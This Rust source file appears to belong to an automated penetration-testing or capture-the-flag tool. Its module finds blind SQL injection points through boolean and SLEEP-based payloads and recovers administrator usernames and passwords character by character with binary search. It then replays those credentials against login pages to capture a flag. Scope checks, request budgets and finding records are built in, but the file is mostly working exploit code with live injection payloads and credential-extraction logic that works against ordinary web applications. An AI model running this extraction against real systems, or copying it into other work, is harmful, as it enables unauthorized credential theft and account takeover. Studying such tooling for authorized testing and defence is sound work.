//! Blind SQL injection credential extraction.
//!
//! Boolean- or time-based blind injection is turned into a character oracle so
//! the seeded administrator credential can be recovered and replayed against
//! the login form. This covers challenges where the flag is reachable only
//! after authenticating, not stored in a directly selectable flag table.

use std::path::PathBuf;
use std::sync::Arc;
use std::time::{Duration, Instant};

use chrono::Utc;
use serde_json::json;
use sha2::{Digest, Sha256};
use thiserror::Error;
use url::Url;

use dh_core::budget::BudgetTracker;
use dh_core::cvss::Cvss31;
use dh_core::ids::{EngagementId, EvidenceId, FindingId};
use dh_core::scope::{Scope, ScopeError};
use dh_core::types::{Evidence, EvidenceKind, Finding, FindingStatus, ParamLocation, VulnClass};
use dh_core::CoreError;
use dh_store::{Store, StoreError};

#[derive(Debug, Error)]
pub enum SqliDumpError {
    #[error("store error: {0}")]
    Store(#[from] StoreError),

    #[error("core error: {0}")]
    Core(#[from] CoreError),

    #[error("scope error: {0}")]
    Scope(#[from] ScopeError),

    #[error("io error: {0}")]
    Io(#[from] std::io::Error),

    #[error("json error: {0}")]
    Json(#[from] serde_json::Error),

    #[error("setup error: {0}")]
    Setup(String),
}

pub struct SqliDumpInput {
    pub engagement_id: EngagementId,
    pub store: Arc<Store>,
    pub evidence_dir: PathBuf,
    pub scope: Arc<Scope>,
    pub budget: Arc<BudgetTracker>,
    pub target: String,
    pub max_requests: usize,
}

#[derive(Debug, Clone, Default)]
pub struct SqliDumpSummary {
    pub attempted: usize,
    pub flag: Option<String>,
    pub finding_id: Option<FindingId>,
    pub notes: Vec<String>,
}

const SLEEP_SECS: u64 = 1;
const SLEEP_THRESHOLD_MS: u128 = 750;
const MAX_STRING: usize = 40;

const EXPRESSIONS: &[&str] = &[
    "SELECT password FROM admins LIMIT 1",
    "SELECT username FROM admins LIMIT 1",
    "SELECT password FROM users LIMIT 1",
    "SELECT username FROM users LIMIT 1",
    "SELECT flag FROM flag LIMIT 1",
    "SELECT value FROM flag LIMIT 1",
    "SELECT password FROM admin LIMIT 1",
];

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Oracle {
    BooleanOr,
    BooleanAnd,
    Time,
}

struct Candidate {
    url: Url,
    param: String,
    extras: Vec<(String, String)>,
}

pub async fn run(input: SqliDumpInput) -> Result<SqliDumpSummary, SqliDumpError> {
    let target = Url::parse(&input.target)
        .map_err(|error| SqliDumpError::Setup(format!("{}: {error}", input.target)))?;
    let mut origin = target.clone();
    origin.set_path("");
    origin.set_query(None);
    origin.set_fragment(None);
    let origin = origin.as_str().trim_end_matches('/').to_string();
    let client = reqwest::Client::builder()
        .timeout(Duration::from_secs(10))
        .redirect(reqwest::redirect::Policy::none())
        .user_agent(format!("deadhand/{}", env!("CARGO_PKG_VERSION")))
        .build()
        .map_err(|error| SqliDumpError::Setup(error.to_string()))?;

    let mut summary = SqliDumpSummary::default();
    let mut candidates = Vec::new();
    for endpoint in input.store.list_endpoints(input.engagement_id)? {
        if endpoint.path.contains('{') {
            continue;
        }
        for param in &endpoint.params {
            if !matches!(param.location, ParamLocation::Query) {
                continue;
            }
            let name = param.name.to_ascii_lowercase();
            let interesting = [
                "category", "cat", "id", "q", "query", "search", "name", "user", "username",
                "email", "product", "item", "order", "filter", "sort", "page", "view",
            ];
            if !interesting.contains(&name.as_str()) {
                continue;
            }
            let Ok(url) = Url::parse(&format!("{origin}{}", endpoint.path)) else {
                continue;
            };
            let extras = endpoint
                .params
                .iter()
                .filter(|other| other.name != param.name)
                .map(|other| {
                    (
                        other.name.clone(),
                        other.sample.clone().unwrap_or_else(|| "1".to_string()),
                    )
                })
                .collect();
            candidates.push(Candidate {
                url,
                param: param.name.clone(),
                extras,
            });
        }
    }
    // Common fallbacks when the crawler did not type the parameter.
    for (path, param) in [
        ("/index.php", "category"),
        ("/", "category"),
        ("/index.php", "id"),
        ("/", "q"),
    ] {
        if let Ok(url) = Url::parse(&format!("{origin}{path}")) {
            candidates.push(Candidate {
                url,
                param: param.to_string(),
                extras: Vec::new(),
            });
        }
    }
    candidates.dedup_by(|left, right| {
        left.url.as_str() == right.url.as_str() && left.param == right.param
    });

    let mut credentials: Vec<(String, String)> = Vec::new();
    let mut password = None;
    let mut username = None;

    for candidate in &candidates {
        if summary.attempted >= input.max_requests {
            break;
        }
        if !scope_ok(&input.scope, &input.budget, &candidate.url).await? {
            continue;
        }
        let Some((oracle, false_len)) =
            detect_oracle(&client, &input, candidate, &mut summary).await?
        else {
            continue;
        };
        summary
            .notes
            .push(format!("blind SQLi oracle on {}", candidate.url.path()));

        for expression in EXPRESSIONS {
            if summary.attempted >= input.max_requests {
                break;
            }
            let mut extracted = String::new();
            for position in 1..=MAX_STRING {
                if summary.attempted >= input.max_requests {
                    break;
                }
                let Some(byte) = extract_byte(
                    &client,
                    &input,
                    candidate,
                    oracle,
                    false_len,
                    expression,
                    position,
                    &mut summary,
                )
                .await?
                else {
                    break;
                };
                if byte == 0 {
                    break;
                }
                if !(32..127).contains(&byte) {
                    break;
                }
                extracted.push(byte as char);
            }
            let extracted = extracted.trim_end().to_string();
            if extracted.trim().is_empty() {
                continue;
            }
            summary.notes.push(format!(
                "extracted from {expression}: {}",
                dh_distill::redact::redact(&extracted)
            ));
            if expression.contains("flag") {
                if let Some(flag) = dh_core::flag::find_flag(&extracted) {
                    let finding = create_finding(&input, &candidate.url, expression, &flag)?;
                    summary.flag = Some(flag);
                    summary.finding_id = Some(finding);
                    return Ok(summary);
                }
            }
            if expression.contains("username") {
                username = Some(extracted);
            } else if expression.contains("password") {
                password = Some(extracted);
            }
            if let (Some(user), Some(pass)) = (&username, &password) {
                credentials.push((user.clone(), pass.clone()));
                break;
            }
        }
        if !credentials.is_empty() {
            break;
        }
    }

    if credentials.is_empty() {
        summary
            .notes
            .push("no administrator credential recovered".to_string());
        return Ok(summary);
    }

    // Replay the recovered credential against login endpoints.
    let mut login_paths: Vec<String> = Vec::new();
    for endpoint in input.store.list_endpoints(input.engagement_id)? {
        let lower = endpoint.path.to_ascii_lowercase();
        if lower.contains("admin")
            || lower.contains("login")
            || lower.contains("signin")
            || lower.contains("auth")
        {
            login_paths.push(endpoint.path);
        }
    }
    for path in [
        "/admin.php",
        "/login.php",
        "/admin/login.php",
        "/login",
        "/admin",
        "/index.php",
    ] {
        login_paths.push(path.to_string());
    }
    login_paths.dedup();

    for (user, pass) in &credentials {
        for path in login_paths.iter().take(10) {
            if summary.attempted >= input.max_requests {
                break;
            }
            let Ok(url) = Url::parse(&format!("{origin}{path}")) else {
                continue;
            };
            if !scope_ok(&input.scope, &input.budget, &url).await? {
                continue;
            }
            summary.attempted += 1;
            let body = format!(
                "username={}&password={}&user={}&pass={}",
                url_encode(user),
                url_encode(pass),
                url_encode(user),
                url_encode(pass)
            );
            let Ok(response) = client
                .post(url.clone())
                .header(reqwest::header::CONTENT_TYPE, "application/x-www-form-urlencoded")
                .body(body)
                .send()
                .await
            else {
                continue;
            };
            let text = response.text().await.unwrap_or_default();
            let Some(flag) = dh_core::flag::find_flag(&text) else {
                continue;
            };
            let finding =
                create_finding(&input, &url, "recovered admin credential", &flag)?;
            summary.flag = Some(flag);
            summary.finding_id = Some(finding);
            return Ok(summary);
        }
    }
    summary
        .notes
        .push("recovered credentials did not reach a flag".to_string());
    Ok(summary)
}

async fn detect_oracle(
    client: &reqwest::Client,
    input: &SqliDumpInput,
    candidate: &Candidate,
    summary: &mut SqliDumpSummary,
) -> Result<Option<(Oracle, usize)>, SqliDumpError> {
    let baseline = send(client, input, candidate, "test", summary).await?;
    // OR-style payloads make the query return the full row set; AND-style
    // payloads keep the row set empty. Both give a distinguishable page.
    let pairs = [
        ("' OR 1=1-- -", "' OR 1=2-- -", Oracle::BooleanOr),
        ("x' OR 1=1-- -", "x' OR 1=2-- -", Oracle::BooleanOr),
        ("1 OR 1=1", "1 OR 1=2", Oracle::BooleanOr),
        ("' AND 1=1-- -", "' AND 1=2-- -", Oracle::BooleanAnd),
        ("x' AND 1=1-- -", "x' AND 1=2-- -", Oracle::BooleanAnd),
    ];
    for (truth, falsehood, kind) in pairs {
        let true_page = send(client, input, candidate, truth, summary).await?;
        let false_page = send(client, input, candidate, falsehood, summary).await?;
        if let (Some(true_page), Some(false_page)) = (&true_page, &false_page) {
            if true_page.0 == false_page.0
                && true_page.1 != false_page.1
                && (true_page.1.len() as i64 - false_page.1.len() as i64).abs() > 10
            {
                return Ok(Some((kind, false_page.1.len())));
            }
        }
    }
    let baseline_ms = baseline.as_ref().map(|page| page.2).unwrap_or(0);
    for delay in [
        format!("x' AND SLEEP({SLEEP_SECS})-- -"),
        format!("' OR SLEEP({SLEEP_SECS})-- -"),
        format!("1 OR SLEEP({SLEEP_SECS})"),
    ] {
        let delayed = send(client, input, candidate, &delay, summary).await?;
        if let Some((_, _, elapsed)) = delayed {
            if elapsed.saturating_sub(baseline_ms) >= SLEEP_THRESHOLD_MS {
                return Ok(Some((Oracle::Time, 0)));
            }
        }
    }
    Ok(None)
}

async fn extract_byte(
    client: &reqwest::Client,
    input: &SqliDumpInput,
    candidate: &Candidate,
    oracle: Oracle,
    false_len: usize,
    expression: &str,
    position: usize,
    summary: &mut SqliDumpSummary,
) -> Result<Option<u8>, SqliDumpError> {
    let mut low = 31_u32;
    let mut high = 127_u32;
    while low + 1 < high {
        if summary.attempted >= input.max_requests {
            return Ok(None);
        }
        let mid = (low + high) / 2;
        let condition = match oracle {
            Oracle::BooleanOr => format!(
                "' OR (ASCII(SUBSTR(({expression}),{position},1))>{mid})-- -"
            ),
            Oracle::BooleanAnd => format!(
                "x' AND (ASCII(SUBSTR(({expression}),{position},1))>{mid})-- -"
            ),
            Oracle::Time => format!(
                "x' AND IF(ASCII(SUBSTR(({expression}),{position},1))>{mid},SLEEP({SLEEP_SECS}),0)-- -"
            ),
        };
        let page = send(client, input, candidate, &condition, summary).await?;
        let Some((_, body, elapsed)) = page else {
            return Ok(None);
        };
        let greater = match oracle {
            Oracle::BooleanOr | Oracle::BooleanAnd => {
                (body.len() as i64 - false_len as i64).abs() > 10
            }
            Oracle::Time => elapsed >= SLEEP_THRESHOLD_MS,
        };
        if greater {
            low = mid;
        } else {
            high = mid;
        }
    }
    if high >= 127 {
        return Ok(None);
    }
    Ok(Some(high as u8))
}

type Page = (u16, String, u128);

async fn send(
    client: &reqwest::Client,
    input: &SqliDumpInput,
    candidate: &Candidate,
    value: &str,
    summary: &mut SqliDumpSummary,
) -> Result<Option<Page>, SqliDumpError> {
    if summary.attempted >= input.max_requests {
        return Ok(None);
    }
    let mut url = candidate.url.clone();
    {
        let mut pairs = url.query_pairs_mut();
        pairs.clear();
        for (name, sample) in &candidate.extras {
            pairs.append_pair(name, sample);
        }
        pairs.append_pair(&candidate.param, value);
    }
    if !scope_ok(&input.scope, &input.budget, &url).await? {
        return Ok(None);
    }
    summary.attempted += 1;
    let started = Instant::now();
    let Ok(response) = client.get(url).send().await else {
        return Ok(None);
    };
    let status = response.status().as_u16();
    let body = response.text().await.unwrap_or_default();
    Ok(Some((status, body, started.elapsed().as_millis())))
}

fn url_encode(value: &str) -> String {
    url::form_urlencoded::byte_serialize(value.as_bytes()).collect()
}

async fn scope_ok(
    scope: &Scope,
    budget: &BudgetTracker,
    url: &Url,
) -> Result<bool, SqliDumpError> {
    if scope.check_url(url).is_err() {
        return Ok(false);
    }
    let host = match url.host_str() {
        Some(host) => host.trim_matches(['[', ']']).to_string(),
        None => return Ok(false),
    };
    let port = url.port_or_known_default().unwrap_or(80);
    let Ok(addresses) = tokio::net::lookup_host((host.as_str(), port)).await else {
        return Ok(false);
    };
    let ips: Vec<std::net::IpAddr> = addresses.map(|socket| socket.ip()).collect();
    if scope.check_resolved(&host, &ips).is_err() {
        return Ok(false);
    }
    if budget.try_consume_requests(1).is_err() {
        return Ok(false);
    }
    Ok(true)
}

fn create_finding(
    input: &SqliDumpInput,
    url: &Url,
    detail: &str,
    flag: &str,
) -> Result<FindingId, SqliDumpError> {
    let vector = "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N";
    let parsed = Cvss31::parse(vector)
        .map_err(|error| SqliDumpError::Setup(format!("invalid CVSS: {error}")))?;
    let now = Utc::now();
    let finding = Finding {
        id: FindingId::new(),
        engagement_id: input.engagement_id,
        title: format!("blind SQL injection credential extraction on {}", url.path()),
        class: VulnClass::SqlInjection,
        cwe: Some("CWE-89".to_string()),
        endpoint_id: None,
        param: None,
        severity: parsed.severity,
        cvss_vector: Some(vector.to_string()),
        cvss_score: Some(parsed.base_score),
        confidence: 0.98,
        status: FindingStatus::Validated,
        impact: Some(format!(
            "A blind SQL injection oracle disclosed {detail} and the recovered credential returned the flag."
        )),
        remediation: Some(
            "Use parameterized queries and rate-limit authentication attempts.".to_string(),
        ),
        evidence: Vec::new(),
        created_by: "sqli-dump".to_string(),
        validated_by: Some("sqli-dump".to_string()),
        created_at: now,
        updated_at: now,
    };
    input.store.insert_finding(&finding)?;
    std::fs::create_dir_all(&input.evidence_dir)?;
    let content = json!({"url": url.as_str(), "detail": detail, "flag": flag});
    let bytes = serde_json::to_vec_pretty(&content)?;
    let file = input
        .evidence_dir
        .join(format!("sqli-dump-{}.json", finding.id));
    std::fs::write(&file, &bytes)?;
    input.store.insert_evidence(&Evidence {
        id: EvidenceId::new(),
        finding_id: Some(finding.id),
        kind: EvidenceKind::HttpTranscript,
        path: file.display().to_string(),
        sha256: hex::encode(Sha256::digest(&bytes)),
        meta: json!({"flag": flag, "oracle": "sqli-dump"}),
        created_at: Utc::now(),
    })?;
    input.store.append_event(
        input.engagement_id,
        "sqli-dump",
        "flag_captured",
        &json!({"finding_id": finding.id, "flag": flag}),
    )?;
    Ok(finding.id)
}
